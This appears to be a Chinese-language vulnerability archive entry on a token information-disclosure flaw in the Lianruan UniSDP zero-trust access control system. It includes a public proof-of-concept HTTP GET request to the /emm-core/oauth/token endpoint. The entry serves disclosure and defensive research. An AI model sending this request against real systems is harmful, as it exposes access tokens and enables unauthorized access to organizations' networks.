---
title: 联软 UniSDP 零信任访问控制系统 token 信息泄露漏洞
cve: ''
severity: 中危
type: Info-Disclosure
vendor: ''
product: 联软UniSDP
published: '2024-08-09'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=755960
biupoc_url: https://poc.biu.life/ti/2tv_xEZvBAmgfb6kEd9Hmu7DeNPlSbEoTyz_Dd-7i0c9M2YG0kExjR_7Pgti3I2vyj4fHT50obMKjc4Dhhp-tCoxOVRe50qMfw3DOGDi3nqSP2EhsgE-aTVDZRG4
references: []
---

# 联软 UniSDP 零信任访问控制系统 token 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2tv_xEZvBAmgfb6kEd9Hmu7DeNPlSbEoTyz_Dd-7i0c9M2YG0kExjR_7Pgti3I2vyj4fHT50obMKjc4Dhhp-tCoxOVRe50qMfw3DOGDi3nqSP2EhsgE-aTVDZRG4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：Info-Disclosure
- **影响产品**：联软UniSDP
- **收录日期**：2024-08-09
- **PoC 状态**：Public

## 描述

联软 UniSDP 零信任访问控制系统存在信息泄露漏洞，该漏洞是由于token接口对用户的权限校验不当导致的。

## PoC

```http
GET /emm-core/oauth/token HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36 Edg/[REDACTED]
```

独立文件：[`pocs/2024/2024_联软-unisdp-零信任访问控制系统-token-信息泄露漏洞.http`](../../pocs/2024/2024_联软-unisdp-零信任访问控制系统-token-信息泄露漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=755960
- 无
